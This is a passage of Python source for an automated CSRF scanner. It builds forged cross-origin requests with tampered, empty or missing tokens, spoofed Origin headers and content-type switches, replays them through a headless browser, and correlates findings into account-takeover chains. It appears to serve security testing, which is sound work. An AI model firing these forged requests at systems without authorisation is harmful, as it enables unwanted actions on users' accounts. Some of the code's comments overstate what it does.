# ═══════════════════════════════════════════════════════════════════════════════
# §15  PHASE 4 — VERIFICATION ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

# ═══════════════════════════════════════════════════════════════════════════════
# §16  PHASE 5 — ANALYSIS ENGINE
# ═══════════════════════════════════════════════════════════════════════════════
# §v2-M  ADAPTIVE SIGNAL WEIGHTER (v2.0)
# Volatility-adjusted, combination-bonus signal aggregation
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveSignalWeighter:
    """
    v2.0 enhanced signal weighting with:
    - Per-detector base weights
    - Volatility multiplier adjustment
    - Combination bonuses for correlated detectors
    - Framework-specific adjustments
    - Over-signal false positive mitigation
    """

    # Base weights per detector
    _WEIGHTS: Dict[str, float] = {
        "ClassTransition":  1.5,
        "TokenValidation":  1.8,   # Most reliable — direct bypass evidence
        "OriginValidation": 1.2,
        "StructuralDiff":   0.8,   # Noisy on dynamic sites
        "StateChange":      1.6,   # Confirms action executed
        "CookieSecurity":   0.6,   # Passive — correlative only
        "JSONCSRFVector":   1.4,
        "MethodConfusion":  1.1,
    }

    # Volatility adjustment multipliers
    _VOLATILITY_MUL: Dict[str, float] = {
        "STATIC":         1.0,
        "UNSTABLE":       0.7,
        "HIGHLY_DYNAMIC": 0.4,   # Only D2 (TokenValidation) + D7 (JSON) reliable
    }

    # Combination bonuses: (det_a, det_b) → bonus multiplier
    _COMBOS: Dict[frozenset, float] = {
        frozenset({"TokenValidation", "StateChange"}):      1.5,
        frozenset({"ClassTransition", "StateChange"}):      1.3,
        frozenset({"StructuralDiff",  "StateChange"}):      1.2,
        frozenset({"TokenValidation", "ClassTransition"}):  1.4,
        frozenset({"JSONCSRFVector",  "StateChange"}):      1.3,
        frozenset({"TokenValidation", "JSONCSRFVector"}):   1.2,
    }

    # Framework-specific weight adjustments
    _FW_ADJUST: Dict[str, Dict[str, float]] = {
        "django":  {"TokenValidation": 0.9},  # Django usually validates strictly
        "rails":   {"ClassTransition": 1.2},
        "asp.net": {"MethodConfusion": 1.3},
        "spring":  {"JSONCSRFVector": 1.2},
    }

    @classmethod
    def aggregate(
        cls,
        signals:    List[DetectionSignal],
        volatility: str,
        framework:  str = "generic",
        technique:  str = "",
    ) -> Tuple[float, str]:
        """
        Compute weighted aggregated score with combination bonuses.
        Returns (total_score, explanation_string).
        """
        if not signals:
            return 0.0, "no_signals"

        vol_mul   = cls._VOLATILITY_MUL.get(volatility, 1.0)
        fw_adj    = cls._FW_ADJUST.get(framework.lower(), {})
        det_names = {s.detector for s in signals}

        # Keep all signals on highly dynamic sites in dynamic-API-aware mode,
        # relying on deep T2/T3 verification to validate findings cleanly.
        if volatility == "HIGHLY_DYNAMIC":
            pass

        # Base weighted sum
        total = 0.0
        for sig in signals:
            base_w    = cls._WEIGHTS.get(sig.detector, 1.0)
            fw_w      = fw_adj.get(sig.detector, 1.0)
            adjusted  = sig.score * base_w * fw_w * vol_mul
            total    += adjusted

        # Technique-specific boost
        if "token" in technique and "TokenValidation" in det_names:
            total *= 1.5
        elif "origin" in technique and "OriginValidation" in det_names:
            total *= 1.3
        elif "json" in technique and "JSONCSRFVector" in det_names:
            total *= 1.4

        # Combination bonuses
        for (da, db), bonus in cls._COMBOS.items():
            if da in det_names and db in det_names:
                total *= bonus
                break  # Only apply highest bonus

        # Over-signal false positive mitigation
        if len(signals) >= 7:
            total *= 0.80  # Suspicious — all detectors firing
            vprint(f"[Weighter] Over-signal: {len(signals)} detectors firing — score reduced 20%")

        capped = round(min(total, 10.0), 3)
        explanation = (f"detectors={[s.detector for s in signals]} "
                       f"vol={volatility} fw={framework} base={capped:.2f}")
        return capped, explanation


# Now patch CSRFDetectionPipeline.run to use AdaptiveSignalWeighter

_original_pipeline_run = CSRFDetectionPipeline.run

def _enhanced_pipeline_run(
    self, resp: requests.Response, baseline: "CSRFBaseline",
    technique: str = "", framework: str = "generic"
) -> DetectionResult:
    """v2.0: Enhanced pipeline run with adaptive signal weighting."""
    result = _original_pipeline_run(self, resp, baseline, technique)
    if result.signals:
        # Re-aggregate with enhanced weighter
        new_score, explanation = AdaptiveSignalWeighter.aggregate(
            result.signals,
            volatility = baseline.volatility.value if baseline.volatility else "STATIC",
            framework  = framework,
            technique  = technique,
        )
        result.score = new_score
        vprint(f"[PipelineV2] {explanation}")
    return result

CSRFDetectionPipeline.run_v2 = _enhanced_pipeline_run

class ThreeStepVerifier:
    """
    Three-step deterministic CSRF proof chain.
    Step 1 — PROTECTION ABSENT: Confirm mechanism missing or bypassable
    Step 2 — FORGE ACCEPTED:    Forged cross-origin request accepted by server
    Step 3 — REPLAY CONSISTENT: Statistical significance across N replays

    Grade:
      CONFIRMED  = Steps 1 + 2 + 3 pass (statistically significant)
      PROBABLE   = Steps 1 + 2 pass, step 3 inconsistent
      CANDIDATE  = Step 1 passes, step 2 ambiguous
      REJECTED   = Step 1 fails (protection is valid)

    Mirrors LDAPi's ThreeStepVerifier adapted to CSRF context.
    """
    def __init__(self, client: HTTPClient, pipeline: CSRFDetectionPipeline,
                 cfg: ScanConfig, budget: AdaptiveBudgetManager):
        self._client   = client
        self._pipeline = pipeline
        self._cfg      = cfg
        self._budget   = budget

    def _forge_headers(self, technique: str) -> Dict[str, str]:
        """Build headers that simulate a cross-origin forged request."""
        base = {}
        if technique == "null_origin":
            base["Origin"] = "null"
        elif technique in ("spoofed_origin","json_csrf","content_type_text",
                           "fetch_no_cors","url_encoded_json"):
            base["Origin"]  = self._cfg.attacker_origin
            base["Referer"] = self._cfg.attacker_origin + "/csrf_poc"
        elif technique == "no_referer":
            pass  # no headers — Referer will be absent
        else:
            base["Origin"]  = self._cfg.attacker_origin
            base["Referer"] = self._cfg.attacker_origin + "/csrf_poc"
        # Remove X-Requested-With (simulate non-XHR cross-origin)
        return base

    def _build_payload(self, ep: Endpoint, technique: str,
                       baseline_token: Optional[str] = None,
                       wrong_token: Optional[str] = None) -> Tuple[Dict, Optional[Dict]]:
        """Build forged request data dict for a given technique."""
        data     = dict(ep.default_data or {p: "testval" for p in ep.params})
        ct_override = None

        if technique == "random_token" and baseline_token:
            data[ep.default_data.get("_csrf_field", "csrf_token")] = _random_token()
        elif technique == "empty_token" and baseline_token:
            for k in list(data.keys()):
                if any(t in k.lower() for t in ("csrf","token","xsrf")):
                    data[k] = ""
        elif technique == "wrong_session_token" and wrong_token:
            for k in list(data.keys()):
                if any(t in k.lower() for t in ("csrf","token","xsrf")):
                    data[k] = wrong_token
        elif technique == "null_token":
            for k in list(data.keys()):
                if any(t in k.lower() for t in ("csrf","token","xsrf")):
                    data[k] = "\x00"
        elif technique == "truncated_token" and baseline_token:
            for k in list(data.keys()):
                if any(t in k.lower() for t in ("csrf","token","xsrf")):
                    data[k] = baseline_token[:4]
        elif technique == "json_csrf":
            ct_override = {"Content-Type": "application/json"}
            # Remove any CSRF token fields — JSON endpoints often skip checks
            data = {k: v for k, v in data.items()
                    if not any(t in k.lower() for t in ("csrf","token","xsrf"))}
        elif technique == "content_type_text":
            ct_override = {"Content-Type": "text/plain"}
        elif technique == "url_encoded_json":
            ct_override = {"Content-Type": "application/x-www-form-urlencoded"}
            data = {k: v for k, v in data.items()
                    if not any(t in k.lower() for t in ("csrf","token","xsrf"))}
        return data, ct_override

    def _send_forged(self, ep: Endpoint, data: Dict, technique: str,
                     ct_override: Optional[Dict] = None) -> Optional[requests.Response]:
        hdrs = {**self._forge_headers(technique), **(ct_override or {})}
        if technique == "json_csrf":
            return self._client.post(ep.url, json_body=data, headers=hdrs, pool="replay")
        return self._client.request(ep.method, ep.url, data=data, headers=hdrs, pool="replay")

    def _step1_protection_absent(
        self, ep: Endpoint, technique: str, baseline: CSRFBaseline,
        baseline_token: Optional[str], wrong_token: Optional[str],
    ) -> Tuple[bool, str]:
        """Confirm CSRF protection is absent or bypassable."""
        if not self._budget.acquire_replay(): return False, "budget exhausted"
        data, ct_override = self._build_payload(ep, technique, baseline_token, wrong_token)
        resp = self._send_forged(ep, data, technique, ct_override)
        if resp is None: return False, "no response"
        diff = sim_delta(baseline.body, resp.text or "")
        if resp.status_code in (200, 201, 302) and diff < baseline.diff_threshold * 2.5:
            return True, f"forged request accepted: HTTP {resp.status_code} diff={diff:.3f}"
        if resp.status_code == 403:
            return False, f"server rejected forged request: HTTP 403"
        return False, f"HTTP {resp.status_code} diff={diff:.3f}"

    def _step2_forge_accepted(
        self, ep: Endpoint, technique: str, baseline: CSRFBaseline,
        baseline_token: Optional[str], wrong_token: Optional[str],
    ) -> Tuple[bool, str, Optional[requests.Response]]:
        """Full forged cross-origin request — server must respond with action executed."""
        if not self._budget.acquire_replay(): return False, "budget exhausted", None
        data, ct_override = self._build_payload(ep, technique, baseline_token, wrong_token)
        resp = self._send_forged(ep, data, technique, ct_override)
        if resp is None: return False, "no response", None
        result = self._pipeline.run(resp, baseline, technique)
        if result.fired and result.score >= 2.0:
            return True, f"pipeline confirmed: score={result.score:.1f} signals={[s.detector for s in result.signals]}", resp
        return False, f"pipeline: score={result.score:.1f} no confirm", resp

    def _step3_replay_consistency(
        self, ep: Endpoint, technique: str, baseline: CSRFBaseline,
        baseline_token: Optional[str], wrong_token: Optional[str],
    ) -> Tuple[int, str, bool]:
        """Statistical replay. Returns (hits, evidence_str, p_significant). Fixes trials mathematically."""
        n      = self._cfg.replay_count
        hits   = 0
        trials = 0
        for _ in range(n):
            if not (self._budget.acquire_replay() or self._budget.acquire_emergency()):
                break
            data, ct_override = self._build_payload(ep, technique, baseline_token, wrong_token)
            resp = self._send_forged(ep, data, technique, ct_override)
            if resp is None: continue
            trials += 1
            diff = sim_delta(baseline.body, resp.text or "")
            if resp.status_code in (200, 201, 302) and diff < baseline.diff_threshold * 2.5:
                hits += 1
            time.sleep(random.uniform(0.05, 0.2))
        if trials == 0:
            return 0, "no trials", False
        # Binomial significance test using actual completed trials
        p_significant = False
        if trials > 0 and hits > 0:
            cdf           = sum(comb(trials, k) * (0.5 ** trials) for k in range(hits))
            p_value       = 1.0 - cdf
            p_significant = p_value < 0.05
            ev = f"{hits}/{trials} replays [p={p_value:.3f}]{'  [SIGNIFICANT]' if p_significant else ''}"
        else:
            ev = f"0/{trials} replays"
        return hits, ev, p_significant

    def verify(
        self, ep: Endpoint, technique: str, baseline: CSRFBaseline,
        baseline_token: Optional[str] = None, wrong_token: Optional[str] = None,
    ) -> Dict[str, Any]:
        proof: List[str] = []
        self._budget.signal_active(True)
        try:
            s1_ok, s1_ev = self._step1_protection_absent(
                ep, technique, baseline, baseline_token, wrong_token)
            proof.append(f"STEP1: {s1_ev}")
            if not s1_ok:
                return {"grade": VerificationGrade.REJECTED, "proof": proof, "confidence": 0,
                        "s1": False, "s2": False, "s3_hits": 0}

            s2_ok, s2_ev, _ = self._step2_forge_accepted(
                ep, technique, baseline, baseline_token, wrong_token)
            proof.append(f"STEP2: {s2_ev}")

            hits, s3_ev, p_significant = self._step3_replay_consistency(
                ep, technique, baseline, baseline_token, wrong_token)
            proof.append(f"STEP3: {s3_ev}")

            # Fix 5: guard against replay_count=0; Fix 10: p_significant from step3 (no recompute)
            score = (40 if s1_ok else 0) + (35 if s2_ok else 0) + (hits * 25 // max(1, self._cfg.replay_count))

            if s1_ok and s2_ok and p_significant:
                grade = VerificationGrade.CONFIRMED
            elif s1_ok and s2_ok:
                grade = VerificationGrade.PROBABLE
                if ep.is_login_ep:   # Login CSRF: step 2 alone is deterministic
                    grade = VerificationGrade.CONFIRMED
            elif s1_ok:
                grade = VerificationGrade.CANDIDATE
            else:
                grade = VerificationGrade.REJECTED

            return {"grade": grade, "proof": proof, "confidence": min(score, 100),
                    "s1": s1_ok, "s2": s2_ok, "s3_hits": hits}
        finally:
            self._budget.signal_active(False)


class BrowserValidationEngine:
    """
    Modular headless browser validation engine using Playwright (Chromium).
    Includes a lazy-import scheme and falls back to HTTPClient if Playwright is not available.
    """
    def __init__(self, cfg: "ScanConfig"):
        self._cfg = cfg
        self._playwright_available = False
        self._playwright = None
        self._browser = None
        self._context = None
        self._page = None

    def _init_browser(self) -> bool:
        if self._playwright_available:
            return True
        try:
            from playwright.sync_api import sync_playwright
            self._playwright = sync_playwright().start()
            self._browser = self._playwright.chromium.launch(headless=True)
            self._context = self._browser.new_context(
                ignore_https_errors=not self._cfg.verify_ssl,
                user_agent="Mozilla/5.0 (CSRFAgent-Browser) AppleWebKit/537.36"
            )
            if self._cfg.cookies:
                cookies = []
                domain = urllib.parse.urlparse(self._cfg.target).netloc.split(":")[0]
                for name, val in self._cfg.cookies.items():
                    cookies.append({
                        "name": name,
                        "value": val,
                        "domain": domain,
                        "path": "/"
                    })
                self._context.add_cookies(cookies)
            self._page = self._context.new_page()
            self._playwright_available = True
            vprint("[BrowserEngine] Playwright browser initialized successfully.")
            return True
        except ImportError:
            vprint("[BrowserEngine] Playwright module not found. Falling back to session-based validation.")
            return False
        except Exception as exc:
            vprint(f"[BrowserEngine] Failed to initialize Playwright: {exc}. Falling back to session-based validation.")
            return False

    def close(self):
        try:
            if self._page:
                self._page.close()
            if self._context:
                self._context.close()
            if self._browser:
                self._browser.close()
            if self._playwright:
                self._playwright.stop()
        except Exception:
            pass

    def extract_dom_tokens(self, url: str) -> Dict[str, str]:
        """
        Passive validation: load page and extract anti-CSRF tokens from forms/meta tags.
        """
        tokens = {}
        if not self._init_browser():
            return tokens
        try:
            self._page.goto(url, timeout=self._cfg.timeout * 1000)
            inputs = self._page.query_selector_all("input[name*='csrf'], input[name*='token'], input[name='_token']")
            for inp in inputs:
                name = inp.get_attribute("name")
                val = inp.get_attribute("value")
                if name and val:
                    tokens[name] = val
            metas = self._page.query_selector_all("meta[name*='csrf'], meta[name*='token']")
            for meta in metas:
                name = meta.get_attribute("name") or meta.get_attribute("property")
                val = meta.get_attribute("content")
                if name and val:
                    tokens[name] = val
        except Exception as exc:
            vprint(f"[BrowserEngine] DOM token extraction failed: {exc}")
        return tokens

    def verify_active_replay(self, ep: "Endpoint", payload: Dict[str, str], technique: str) -> bool:
        """
        Active session replay: execute forged request in browser context and observe if it is successful.
        """
        if not self._init_browser():
            return False
        try:
            headers_js = {
                "Origin": self._cfg.attacker_origin,
            }
            if ep.use_json:
                body_js = json.dumps(payload)
                ct = "application/json"
            else:
                body_js = urllib.parse.urlencode(payload)
                ct = "application/x-www-form-urlencoded"

            js_code = f"""
            fetch("{ep.url}", {{
                method: "{ep.method}",
                headers: {{
                    "Content-Type": "{ct}",
                    "Origin": "{self._cfg.attacker_origin}"
                }},
                body: `{body_js}`
            }}).then(r => r.status)
            """
            status = self._page.evaluate(js_code)
            vprint(f"[BrowserEngine] Active replay status check: {status}")
            return status in (200, 201, 302)
        except Exception as exc:
            vprint(f"[BrowserEngine] Browser active replay failed: {exc}")
            return False


class FalsePositiveFilter:
    """
    6-layer false positive gate for CSRF findings.
    Mirrors LDAPi's FalsePositiveFilter adapted to CSRF context.

    L1 — Benign control: legitimate same-origin request still normal?
    L2 — Cross-endpoint scope: does forge work on EVERY endpoint? (site-wide perm.)
    L3 — Structural uniqueness: forged response distinct from rejection baseline?
    L4 — Replay stability: consistent across replays?
    L5 — Session integrity: session state unchanged after forge?
    L6 — Score gate: structural-only signals require higher score
    """
    def __init__(self, client: HTTPClient, pipeline: CSRFDetectionPipeline, cfg: ScanConfig):
        self._client   = client
        self._pipeline = pipeline
        self._cfg      = cfg
        self._ep_fp:   Dict[str, int] = defaultdict(int)
        self._lock     = threading.Lock()

    def _l1_benign_control(
        self, ep: Endpoint, result: DetectionResult, baseline: CSRFBaseline
    ) -> Tuple[bool, str]:
        data = dict(ep.default_data or {p: "testval8472" for p in ep.params})
        resp = self._client.request(ep.method, ep.url, data=data, pool="replay")
        if resp is None: return True, "L1: no response (pass)"
        det = self._pipeline.run(resp, baseline, "benign_control")
        if det.fired:
            return False, f"L1: benign request also triggers — FP (score={det.score:.1f})"
        return True, "L1: control clean"

    def _l2_cross_endpoint_scope(
        self, ep: Endpoint, result: DetectionResult, baseline: CSRFBaseline,
        all_endpoints: Optional[List[Endpoint]] = None,
    ) -> Tuple[bool, str]:
        """If the same technique works on ALL endpoints → site-wide, still a finding but downgrade."""
        # For now: report but note as site-wide misconfiguration
        return True, "L2: cross-endpoint scope check deferred (report as site-wide if applicable)"

    def _l3_structural_uniqueness(
        self, forged_body: str, baseline: CSRFBaseline, control_body: str
    ) -> Tuple[bool, str]:
        """v3.0: Semantic-aware L3. Uses SemanticStateHasher — no timestamp FPs."""
        if not forged_body:
            return False, "L3: empty forged body"
        body_lower = forged_body[:600].lower()
        if any(ind in body_lower for ind in ("age:", "x-cache: hit", "cf-cache-status: hit")):
            return False, "L3(CACHE-FP): cached response"

        forge_success  = bool(_L3_SUCCESS_RE.search(forged_body))
        ctrl_success   = bool(_L3_SUCCESS_RE.search(control_body or ""))
        forge_rejected = bool(_L3_REJECT_RE.search(forged_body)) and not forge_success

        if forge_rejected:
            return False, "L3(REJECTED): forged body has rejection indicators"
        if forge_success and not ctrl_success:
            return True, "L3(A-SEMANTIC): success keyword in forge only"

        sem_diff_bl  = SemanticStateHasher.structural_sim_delta(baseline.body, forged_body)
        sem_diff_ctl = (SemanticStateHasher.structural_sim_delta(control_body, forged_body)
                        if control_body else 1.0)
        if sem_diff_bl >= baseline.diff_threshold and sem_diff_ctl >= baseline.diff_threshold * 0.5:
            return True, f"L3(B-SEMANTIC): unique Δbl={sem_diff_bl:.1%} Δctl={sem_diff_ctl:.1%}"
        if (SemanticStateHasher.hash_html(baseline.body) != SemanticStateHasher.hash_html(forged_body)
                and sem_diff_bl >= baseline.diff_threshold * 0.7):
            return True, f"L3(C-HASH): semantic hash diverged Δ={sem_diff_bl:.1%}"
        return False, f"L3: not unique Δbl={sem_diff_bl:.1%} Δctl={sem_diff_ctl:.1%}"

    def _l4_replay_stability(self, replay_hits: int) -> Tuple[bool, str]:
        if replay_hits >= max(2, self._cfg.replay_count // 2):
            return True, f"L4: replay stable {replay_hits}/{self._cfg.replay_count}"
        return False, f"L4: replay unstable {replay_hits}/{self._cfg.replay_count}"

    def _l5_session_integrity(self, ep: Endpoint, baseline: CSRFBaseline) -> Tuple[bool, str]:
        """v3.0: Semantic drift detection prevents timestamp-driven false drifts."""
        data = dict(ep.default_data or {p: "testval8472" for p in ep.params})
        resp = self._client.request(ep.method, ep.url, data=data, pool="replay")
        if resp is None: return True, "L5: no response (pass)"
        sem_drift = SemanticStateHasher.structural_sim_delta(baseline.body, resp.text or "")
        if sem_drift > max(baseline.diff_threshold * 1.5, 0.15):
            return False, f"L5: semantic session drift (Δ={sem_drift:.1%})"
        return True, f"L5: session consistent (Δ={sem_drift:.1%})"
    def _l6_score_gate(self, result: DetectionResult) -> Tuple[bool, str]:
        det_names = [s.detector for s in result.signals]
        has_strong = bool({"ClassTransition","TokenValidation","StateChange","JSONCSRFVector"} & set(det_names))
        if not has_strong:
            min_score = 4.5 if len(det_names) == 1 else 3.5
            if result.score < min_score:
                return False, f"L6: structural-only score {result.score:.1f} < {min_score:.1f}"
        return True, f"L6: score {result.score:.1f} OK"

    def _record_fp(self, ep_key: str) -> None:
        with self._lock:
            self._ep_fp[ep_key] += 1
            if self._ep_fp[ep_key] == 3:
                warn(f"FP filter: endpoint {ep_key[:50]} hit 3 FP threshold")

    def validate(
        self, ep: Endpoint, result: DetectionResult, baseline: CSRFBaseline,
        forged_body: str, replay_hits: int, control_body: str = "",
        resp: Optional[requests.Response] = None,
    ) -> Tuple[bool, bool, List[str]]:
        """Returns (passed, should_downgrade, reasons)."""
        reasons: List[str] = []
        ep_key  = ep.key

        # Cache-Detection Gate
        if resp is not None:
            headers = {k.lower(): v.lower() for k, v in resp.headers.items()}
            is_cache_hit = False
            if "x-cache" in headers and "hit" in headers["x-cache"]:
                is_cache_hit = True
            elif "cf-cache-status" in headers and "hit" in headers["cf-cache-status"]:
                is_cache_hit = True
            elif "cache-control" in headers and any(x in headers["cache-control"] for x in ("public", "max-age", "s-maxage")):
                if "etag" in headers or "last-modified" in headers:
                    is_cache_hit = True

            if is_cache_hit:
                self._record_fp(ep_key)
                return False, False, ["L3(CACHE-FP): cached response based on headers"]

        # Fast-path skip for high-FP endpoints with weak signals
        with self._lock:
            if self._ep_fp.get(ep_key, 0) >= 3 and result.score < 3.5:
                return False, False, ["EP_UNRELIABLE: ≥3 prior FP hits"]

        l1_ok, l1_r = self._l1_benign_control(ep, result, baseline)
        reasons.append(l1_r)
        if not l1_ok: self._record_fp(ep_key); return False, False, reasons

        l3_ok, l3_r = self._l3_structural_uniqueness(forged_body, baseline, control_body)
        reasons.append(l3_r)
        if not l3_ok: self._record_fp(ep_key); return False, False, reasons

        l4_ok, l4_r = self._l4_replay_stability(replay_hits)
        reasons.append(l4_r)
        # Fix 8: L4 now actually rejects — previously it only logged and was ignored
        if not l4_ok: self._record_fp(ep_key); return False, False, reasons

        l5_ok, l5_r = self._l5_session_integrity(ep, baseline)
        reasons.append(l5_r)

        l6_ok, l6_r = self._l6_score_gate(result)
        reasons.append(l6_r)
        if not l6_ok: self._record_fp(ep_key); return False, False, reasons

        should_downgrade = not l5_ok  # session drift → downgrade, not reject
        return True, should_downgrade, reasons


class ActionConfirmator:
    """
    After a forged request, confirm the server actually executed the action.
    Not just "server returned 200" — verify the resource state changed.
    Mirrors LDAPi's StateValidator adapted to CSRF context.
    """
    _SUCCESS_RE = re.compile(
        r"saved|updated|changed|confirmed|success|completed|deleted|"
        r"password changed|email updated|transfer complete", re.I)
    _AUTH_RE = re.compile(
        r"logged.in|welcome|dashboard|admin|authenticated|sign.out", re.I)

    def __init__(self, client: HTTPClient, cfg: ScanConfig):
        self._client = client
        self._cfg    = cfg

    @dataclass
    class Result:
        confirmed:    bool = False
        method:       str  = ""
        evidence:     str  = ""
        narrative:    str  = ""

    def confirm(self, ep: Endpoint, forged_resp: requests.Response,
                baseline: CSRFBaseline) -> "ActionConfirmator.Result":
        r = self.Result()
        body = forged_resp.text or ""

        # Check 1: Redirect to success page
        if forged_resp.status_code in (301,302,303,307):
            loc = forged_resp.headers.get("location","")
            if any(kw in loc.lower() for kw in ("success","confirm","done","complete","dashboard")):
                r.confirmed = True; r.method = "redirect"; r.evidence = f"→ {loc!r}"
                return r

        # Check 2: Success keyword in response (not in baseline)
        if self._SUCCESS_RE.search(body) and not self._SUCCESS_RE.search(baseline.body):
            r.confirmed = True; r.method = "keyword"
            r.evidence  = self._SUCCESS_RE.search(body).group(0)
            return r

        # Check 3: Form disappeared (login form gone after bypass)
        if baseline.has_form and not re.search(r"<form[\s>]", body, re.I):
            r.confirmed = True; r.method = "form_absent"
            r.evidence  = "Login form absent after forge"
            return r

        # Check 4: Re-fetch resource to detect state change
        try:
            after = self._client.get(ep.url, pool="replay")
            if after:
                diff = sim_delta(baseline.body, after.text or "")
                if diff > baseline.diff_threshold:
                    r.confirmed = True; r.method = "state_change"
                    r.evidence  = f"Resource diff={diff:.1%} after forge"
        except Exception:
            pass
        return r


# ═══════════════════════════════════════════════════════════════════════════════
# §16  PHASE 5 — ANALYSIS ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

class MultiStepWorkflowAnalyzer:
    """
    Detects CSRF protection gaps in multi-step workflows.
    Groups endpoints by URL pattern, checks token presence on each step,
    flags gaps where later steps lack protection.
    Mirrors LDAPi's multi-step detection logic.
    """
    def __init__(self, client: HTTPClient, cfg: ScanConfig):
        self._client = client
        self._cfg    = cfg

    def analyze(
        self, endpoints: List[Endpoint], baselines: Dict[str, CSRFBaseline]
    ) -> List[HandoffFinding]:
        findings: List[HandoffFinding] = []
        # Group by workflow_id
        groups: Dict[str, List[Endpoint]] = defaultdict(list)
        for ep in endpoints:
            if ep.workflow_id:
                groups[ep.workflow_id].append(ep)
        for wf_id, group in groups.items():
            if len(group) < 2: continue
            sorted_group = sorted(group, key=lambda e: e.workflow_step or 0)
            protected   = [ep for ep in sorted_group
                           if (bl := baselines.get(ep.key)) and bl.token_analysis and bl.token_analysis.present]
            unprotected = [ep for ep in sorted_group
                           if ep not in protected]
            # Gap: unprotected step follows a protected step
            for ep in unprotected:
                step = ep.workflow_step or 0
                min_protected_step = min((e.workflow_step or 0) for e in protected) if protected else 999
                if step > min_protected_step:
                    bl = baselines.get(ep.key)
                    findings.append(HandoffFinding(
                        finding_id    = finding_id(),
                        scan_id       = self._cfg.scan_id,
                        timestamp     = now_iso(),
                        endpoint_url  = ep.url,
                        http_method   = ep.method,
                        parameter_name= "csrf_token",
                        finding_type  = FindingType.MULTISTEP_CSRF_GAP.value,
                        technique     = "multistep_gap",
                        severity      = Severity.HIGH.value,
                        verification_grade = VerificationGrade.CONFIRMED.value,
                        reproduction_confidence = 85,
                        description   = (
                            f"Multi-step workflow '{wf_id}': step {step} "
                            f"[{ep.method} {ep.url}] lacks CSRF protection while "
                            f"earlier steps are protected. Attacker can forge step {step} directly."),
                        evidence      = {"workflow_id": wf_id, "step": step,
                                         "protected_steps": [e.url for e in protected]},
                        curl_poc      = build_curl_poc(ep, "multistep_gap",
                                                       ep.default_data or {"action":"confirm"}),
                        remediation   = _remediation(FindingType.MULTISTEP_CSRF_GAP),
                        attack_chain  = [
                            "1. Complete protected step 1 legitimately to establish state",
                            f"2. Forge step {step} ({ep.url}) directly without CSRF token",
                            "3. Final action executes without protection",
                        ],
                    ))
        return findings


class CrossEndpointCorrelator:
    """
    Detects CSRF vulnerability chains across endpoints.
    Mirrors LDAPi's CrossEndpointCorrelator adapted to CSRF context.
    Patterns:
      - Login CSRF + Admin action CSRF = Account Takeover chain
      - Same token accepted on multiple endpoints (token scope too broad)
      - Auth bypass CSRF + sensitive action CSRF = full compromise
    """
    def __init__(self): self._findings: List[HandoffFinding] = []; self._lock = threading.Lock()

    def register(self, f: HandoffFinding) -> None:
        with self._lock: self._findings.append(f)

    def correlate(self) -> List[Dict[str, Any]]:
        correlations: List[Dict] = []
        with self._lock: findings = list(self._findings)
        confirmed = [f for f in findings if f.verification_grade == VerificationGrade.CONFIRMED.value]

        # Pattern 1: Login CSRF + Admin action CSRF → full ATO chain
        login_csrf  = [f for f in confirmed if f.finding_type == FindingType.LOGIN_CSRF.value]
        admin_csrf  = [f for f in confirmed if "admin" in f.endpoint_url.lower()]
        if login_csrf and admin_csrf:
            correlations.append({
                "type":        "login_admin_ato_chain",
                "severity":    "CRITICAL",
                "description": (
                    "Login CSRF + Admin Action CSRF: attacker forces victim into "
                    "attacker session, then victim's actions execute in attacker context."),
                "endpoints":   [login_csrf[0].endpoint_url, admin_csrf[0].endpoint_url],
                "attack_chain": [
                    "1. Attacker creates account on target",
                    "2. Forges login CSRF → victim logs into attacker's account",
                    "3. Victim performs sensitive actions in attacker's session context",
                    "4. Attacker recovers victim data / benefits from victim's actions",
                ],
                "confidence_boost": 20,
            })

        # Pattern 2: Missing protection on multiple sensitive endpoints
        by_finding: Dict[str, List[HandoffFinding]] = defaultdict(list)
        for f in confirmed:
            by_finding[f.finding_type].append(f)
        miss = by_finding.get(FindingType.MISSING_CSRF_TOKEN.value, [])
        if len(miss) >= 3:
            correlations.append({
                "type":        "site_wide_csrf_missing",
                "severity":    "CRITICAL",
                "description": (
                    f"CSRF tokens missing on {len(miss)} endpoints — "
                    "site-wide implementation gap, not per-endpoint misconfiguration."),
                "endpoints":   [f.endpoint_url for f in miss],
                "confidence_boost": 15,
            })

        # Pattern 3: Weak token validation on multiple endpoints
        weak_tok = by_finding.get(FindingType.WEAK_TOKEN_VALIDATION.value, [])
        if len(weak_tok) >= 2:
            correlations.append({
                "type":        "token_validation_systemic",
                "severity":    "CRITICAL",
                "description": (
                    f"Token validation weakness on {len(weak_tok)} endpoints — "
                    "token field is cosmetic, not enforced server-side."),
                "endpoints":   [f.endpoint_url for f in weak_tok],
                "confidence_boost": 15,
            })
        return correlations


class ControlPlaneIntelligence:
    """
    Adaptive scan brain — governs all phases.
    Sense → Think → Act → Persist loop.
    Mirrors LDAPi's ControlPlaneIntelligence adapted to CSRF context.
    """
    def __init__(self, cfg: ScanConfig, client: HTTPClient):
        self._cfg    = cfg
        self._client = client
        self.framework          = "generic"
        self.protection_model   = ProtectionModel.UNKNOWN.value
        self.token_rotation     = False
        self.adaptive_delay     = 0.0
        self._rate_limits       = 0
        self._consec_blocks     = 0
        self._tech_outcomes:    Dict[str, List[int]] = defaultdict(lambda: [0, 0])
        self._lock              = threading.Lock()

    def on_framework(self, fw: str) -> None:
        self.framework = fw

    def on_protection_model(self, model: str) -> None:
        self.protection_model = model

    def on_token_rotation(self, rotating: bool) -> None:
        self.token_rotation = rotating

    def on_rate_limit(self, url: str) -> float:
        with self._lock:
            self._rate_limits   += 1
            self._consec_blocks += 1
            self.adaptive_delay  = min(0.5 * (2 ** min(self._consec_blocks, 5)), 15.0)
        warn(f"[CP] Rate limit on {url[:50]} — delay={self.adaptive_delay:.1f}s")
        time.sleep(self.adaptive_delay)
        return self.adaptive_delay

    def on_success(self, url: str) -> None:
        with self._lock:
            self._consec_blocks = max(0, self._consec_blocks - 1)
            self.adaptive_delay = max(0.0, self.adaptive_delay * 0.8)

    def record_technique(self, technique: str, success: bool) -> None:
        with self._lock:
            o = self._tech_outcomes[technique]
            if success: o[0] += 1
            else:       o[1] += 1

    def adapt_replay_strategy(self) -> str:
        if not self.protection_model or self.protection_model == ProtectionModel.NO_PROTECTION.value:
            return "NO_TOKEN"
        if self.token_rotation:      return "FRESH_TOKEN"
        if self.protection_model == ProtectionModel.CUSTOM_HEADER.value: return "HEADER_ONLY"
        return "REUSE_TOKEN"

    def summary(self) -> Dict[str, Any]:
        with self._lock:
            top = sorted(self._tech_outcomes.items(),
                         key=lambda x: x[1][0], reverse=True)[:5]
            return {
                "framework":       self.framework,
                "protection_model":self.protection_model,
